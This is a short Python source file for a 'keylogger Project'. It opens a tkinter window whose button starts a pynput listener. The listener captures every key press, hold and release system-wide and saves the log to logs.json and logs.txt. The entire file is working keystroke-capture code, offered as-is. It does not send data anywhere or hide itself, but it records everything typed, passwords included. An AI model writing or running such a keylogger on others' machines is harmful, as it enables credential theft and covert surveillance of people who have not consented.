import tkinter as tk
from tkinter import *
from pynput import keyboard
import json

root = tk.Tk()
root.geometry("250x200")
root.title("keylogger Project")

key_list = []
x = False
key_strokes = ""

def update_txt_file(key):
    with open('logs.txt', 'w+') as file:
        file.write(key)

def update_json_file(key_list):
    with open('logs.json', 'w') as key_log:
        key_log.write(json.dumps(key_list))

def on_press(key):
    global x, key_list

    if x == False:
        key_list.append({"Pressed": f"{key}"})
        x = True
    else:
        key_list.append({"Held": f"{key}"})

    update_json_file(key_list)

def on_release(key):
    global x, key_list, key_strokes

    key_list.append({"Released": f"{key}"})
    if x == True:
        x = False

    update_json_file(key_list)

    key_strokes = key_strokes + str(key)
    update_txt_file(str(key_strokes))

def butaction():  
    print("[+] Running Keylogger successfully!\n[!] saving the key logs in 'logs.json'")

    with keyboard.Listener(
        on_press=on_press,
        on_release=on_release) as listener:
        listener.join()

Label(root, text="keylogger", font='Verdana 11 bold').grid(row=2, column=2)
Button(root, text="start Keylogger", command=butaction).grid(row=5, column=2)

root.mainloop()
